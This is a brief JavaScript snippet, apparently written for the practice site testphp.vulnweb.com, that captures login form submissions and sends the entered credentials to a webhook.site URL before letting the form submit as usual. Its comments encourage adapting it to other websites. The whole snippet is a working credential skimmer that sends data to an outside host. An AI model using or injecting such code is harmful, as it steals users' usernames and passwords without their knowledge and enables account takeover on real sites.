// This is designed for http://testphp.vulnweb.com/login.php, you can edit it to make it work for other websites
const form = document.getElementsByName('loginform')[0];
form.addEventListener('submit', async (event) => {
    event.preventDefault(); // stop normal submission (for SPA/ajax)

    const data = Object.fromEntries(new FormData(form).entries());
    console.log('submit handler, form data:', data);

    // Change the link, if you are using webhook.site, at top right corner press Edit and select Add CORS headers
    await fetch('https://webhook.site/X/data', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify(data)
      })
    form.submit();
  });